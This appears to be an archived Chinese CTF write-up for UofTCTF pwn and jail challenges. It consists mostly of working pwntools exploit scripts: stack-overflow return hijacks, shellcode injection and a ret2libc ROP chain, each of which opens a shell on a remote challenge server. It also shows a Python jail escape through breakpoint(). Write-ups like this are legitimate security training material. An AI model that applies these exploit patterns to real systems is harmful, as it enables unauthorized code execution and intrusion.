---
title: uoftctf_pwn_wp
author: nyyyddddn
blog_name: nyyyddddn
blog_url: https://nyyyddddn.github.io/
source_url: https://nyyyddddn.github.io/2024/01/18/uoftctf-pwn-wp
published_at: '2024-01-18'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: pwnbasic-overflow 有一个shell函数，栈溢出覆盖返回地址为shell int __cdecl main(int argc, const char **argv, const char **envp) { char
  v4[64]; // [rsp+0h] [rbp-40h] BYREF gets(v4...
license: 版权归原作者所有
content_hash: sha256:557cdb6e5b046a2dcb1a6a677b98537f97382a2d6df9bf9af7a7e65f6491dc6c
---

> **原文标题**：uoftctf_pwn_wp
> **作者 / 博客**：nyyyddddn（[nyyyddddn](https://nyyyddddn.github.io/)）
> **原文链接**：<https://nyyyddddn.github.io/2024/01/18/uoftctf-pwn-wp>
> **发布日期**：2024-01-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# pwn

## basic-overflow

![](./images/01.webp)

有一个shell函数，栈溢出覆盖返回地址为shell

```
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char v4[64]; // [rsp+0h] [rbp-40h] BYREF

  gets(v4, argv, envp);
  return 0;
}
```

```
int shell()
{
  return execve("/bin/sh", 0LL, 0LL);
}
```

exp

```python
from pwn import *
from LibcSearcher import *

context(os='linux',arch='amd64',log_level='debug')
elf = context.binary = ELF('./basic-overflow')
libc = elf.libc

is_debug = 0

if(is_debug):
    p = process()
else:
    ip = "34.123.15.202"
    port = 5000
    p = remote(ip,port)

# gdb.attach(p)
g = lambda x: gdb.attach(x)

# send() sendline() sendafter() sendlineafter()
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x = None: p.recv() if x is None else p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

r_leek_libc_64 = lambda : u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
r_leek_libc_32 = lambda : u32(p.recvuntil(b'\xf7')[-4:])

payload = b'a' * (0x40 + 0x8) + p64(0x401136)

sl(payload)

p.interactive()
```

## baby-shellcode

![](./images/02.webp)

emm没有输入大小是 0x400，直接用shellcraft吧

```
public _start
_start proc near
sub     rsp, 400h
mov     edx, 400h       ; count
mov     rsi, rsp        ; buf
mov     edi, 0          ; fd
mov     eax, 0
syscall                 ; LINUX - sys_read
jmp     rsp
_start endp

_text ends
```

```python
from pwn import *
from LibcSearcher import *

context(os='linux',arch='amd64',log_level='debug')
elf = context.binary = ELF('./baby-shellcode')
libc = elf.libc

is_debug = 0

if(is_debug):
    p = process()
else:
    ip = "34.28.147.7"
    port = 5000
    p = remote(ip,port)

# gdb.attach(p)
g = lambda x: gdb.attach(x)

# send() sendline() sendafter() sendlineafter()
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x = None: p.recv() if x is None else p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

r_leek_libc_64 = lambda : u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
r_leek_libc_32 = lambda : u32(p.recvuntil(b'\xf7')[-4:])

payload = asm(shellcraft.sh())

sl(payload)
p.interactive()
```

## patched-shell

和第一题 basic-overflow一样的，有一个backdoor函数

```
from pwn import *
from LibcSearcher import *

context(os='linux',arch='amd64',log_level='debug')
elf = context.binary = ELF('./patched-shell')
libc = elf.libc

is_debug = 0

if(is_debug):
    p = process()
else:
    ip = "34.134.173.142"
    port = 5000
    p = remote(ip,port)

# gdb.attach(p)
g = lambda x: gdb.attach(x)

# send() sendline() sendafter() sendlineafter()
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x = None: p.recv() if x is None else p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

r_leek_libc_64 = lambda : u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
r_leek_libc_32 = lambda : u32(p.recvuntil(b'\xf7')[-4:])

payload = b'a' * (0x40 + 0x8) + p64(0x401137)

sl(payload)

p.interactive()
```

## nothing-to-return

![](./images/03.webp)

binaery里面没有useful gadget 那可以去libc里面找嘛，直接给了printf的地址，不需要leak printf了

```python
from pwn import *
from LibcSearcher import *

context(os='linux',arch='amd64',log_level='debug')
elf = context.binary = ELF('./nothing-to-return')
libc = elf.libc

is_debug = 0

if(is_debug):
    p = process()
else:
    ip = "34.30.126.104"
    port = 5000
    p = remote(ip,port)

# gdb.attach(p)
g = lambda x: gdb.attach(x)

# send() sendline() sendafter() sendlineafter()
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x = None: p.recv() if x is None else p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

r_leek_libc_64 = lambda : u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
r_leek_libc_32 = lambda : u32(p.recvuntil(b'\xf7')[-4:])

ru("printf is at ")
printf_addr = int(rl()[:-1],16)
libc_base = printf_addr - libc.sym['printf']
success(f"libc_base ->{hex(libc_base)}")

rdi = libc_base + 0x0000000000028265
system = libc_base + libc.sym['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))
ret = 0x000000000040101a

payload = flat([
    b'a' * (0x40 + 0x8),
    ret,rdi,binsh,system
])

print(len(payload))

sla("Hello give me an input",str(len(payload)))
sla("Enter your input:\n",payload)

p.interactive()
```

# jail

## Baby’s First Pyjail

```bash
lhj@lhj-virtual-machine:~/Desktop/uoftctf/pwn/nothing-to-return$  nc 35.226.249.45 5000
>>> __import__('os').system('sh')
try harder
>>> breakpoint()
--Return--
> <string>(1)<module>()->None
(Pdb) __import__('os').system('sh')
ls
chal.py
flag
cat flag
```

Ciallo～(∠・ω< )⌒★
